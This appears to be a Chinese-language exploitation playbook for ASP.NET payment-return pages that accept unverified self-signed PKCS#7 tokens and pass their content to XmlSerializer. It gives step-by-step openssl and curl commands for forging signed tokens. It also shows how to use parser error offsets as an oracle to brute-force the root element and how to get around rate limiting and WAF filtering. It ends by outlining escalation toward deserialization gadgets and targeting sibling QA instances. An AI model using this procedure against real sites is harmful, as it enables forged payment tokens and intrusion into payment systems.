# PKCS#7 SignedData 自签签名未校验 → XmlSerializer 反序列化（token= 通道）

## 适用面
ASP.NET（MVC/WebForms）收款、支付回跳类页面，形如：

    GET /Pago/Index?token=<url-encoded base64(DER PKCS#7 SignedData)>

服务端把 token base64 解码 → ASN.1/PKCS#7 解析 → 校验（缺失或仅自洽）→ 取出
SignedData 正文 → 当作 XML 交给 XmlSerializer.Deserialize。
关键缺陷点：**没有把签名者证书与受信证书库/固定指纹比对**，自签证书生成的合法
PKCS#7 就能通过，正文完全由攻击者控制。同时解析异常原文回显 → 错误 oracle。

## 前置条件
- 目标存在 /Pago/Index?token= 入口，匿名可达（无 token 时通常 302 到错误页）
- 本机 openssl（3.x 已验证）、curl；curl 必须走 OpenSSL 栈
  （python/urllib3 在本类站点常被 F5 握手失败，不能用它下"不可利用"结论）
- 请求间隔 ≥2s，密集发包会被前置拦截
- 本机跑代理时 curl 必须 --noproxy '*'，否则拿到代理错误页

## 步骤 0 — 建立并确认 oracle

    curl -sS --noproxy '*' -i  "https://<HOST>/Pago/Index"
    # 期望：302 Location: /Error（说明 token 缺失被前置判断拦下）

    curl -sS --noproxy '*'    "https://<HOST>/Pago/Index?token=AAAA"
    # 期望：200，页面 Descripción 栏 -> "ASN1 bad tag value met."
    # 说明：token 先 base64 解码再按 ASN.1 解析

    curl -sS --noproxy '*'    "https://<HOST>/Pago/Index?token=notbase64!!"
    # 期望：200，"The input is not a valid Base-64 string ..."
    # 说明：异常原文回显，构成稳定 oracle

## 步骤 1 — 自签证书生成 PKCS#7

    printf 'HELLO' > c.txt
    openssl req -x509 -newkey rsa:2048 -keyout k.pem -out c.pem -days 3 -nodes -subj /CN=test
    openssl cms -sign -in c.txt -signer c.pem -inkey k.pem -outform DER -nodetach -out s.der
    TOKEN=$(base64 -w0 s.der)
    curl -sS --noproxy '*' -G "https://<HOST>/Pago/Index" --data-urlencode "token=$TOKEN"

    # 期望回显：There is an error in XML document (1, 1).
    # 判读：签名校验通过（否则会报签名/证书错误），正文 "HELLO" 已到 XmlSerializer

## 步骤 2 — 证明 XML 内容可控

    正文 HELLO                                      -> There is an error in XML document (1, 1).
    正文 <a/>                                       -> There is an error in XML document (1, 2).
    正文 <root><x>1</x></root>                      -> There is an error in XML document (1,23).
    正文 <?xml version="1.0" encoding="utf-8"?><a/> -> There is an error in XML document (1, 40).
                                                        （该正文 39 字符，声明也计入偏移）

    位置坐标随正文长度/声明严格变化 = 反序列化器读的确实是攻击者提供的字节。
    由于偏移可精确预测，可用来做根元素名 / 命名空间爆破的 oracle：
    逐字符猜根元素名，看坐标是否按预期前移。

## 判据汇总
| 现象 | 含义 |
|---|---|
| ASN1 bad tag value met. | base64 解开了，但不是合法 PKCS#7（格式层） |
| The input is not a valid Base-64 string | base64 层失败 |
| There is an error in XML document (1, N) | **签名被接受、XML 已进反序列化器**（本漏洞成立） |
| 302 /Error | 未带 token 或被前置校验拦下 |
| 签名/证书相关错误 | 该实例做了证书校验，本打法不适用 |

## 多实例
同一套代码常同时部署在主站与同级 QA/预发实例上，主站通了应顺带验证同级实例
（注意 QA 环境常不要求 TLS 链路一致，回显更宽容）。

## 推进到可利用（本目标未完成的部分）
- 需要目标业务的合法 XML 根元素名与命名空间，才能构造业务对象而不是解析错误。
- 取得方式：走一次正常业务流程抓真实 token，base64 解码后把 PKCS#7 正文
  导出来看根元素；或从站点 JS/配置泄漏里找类型名；也可用上面的偏移 oracle 爆破。
- 拿到 schema 后再评估 XmlSerializer 的类型绑定面（是否允许指定类型、是否有
  gadget），否则本条仅停留在"签名校验缺失 + 错误 oracle"，不足以定级更高。

## 失败常见原因
1. base64 带换行/未 URL 编码 → 停在 ASN1 或 Base64 错误。
2. 用了 `openssl cms -sign -stream`（detached）→ 服务端取不到正文。
3. shell 未 `-w0` 去掉 base64 换行。
4. 走本机代理 → 假响应。
5. 目标严格校验证书链 → 任何自签 token 都会被拒不进入 XML 解析。
6. 用 python/urllib3 发请求被 TLS/WAF 拦掉，误判为签名校验 → 改用 curl。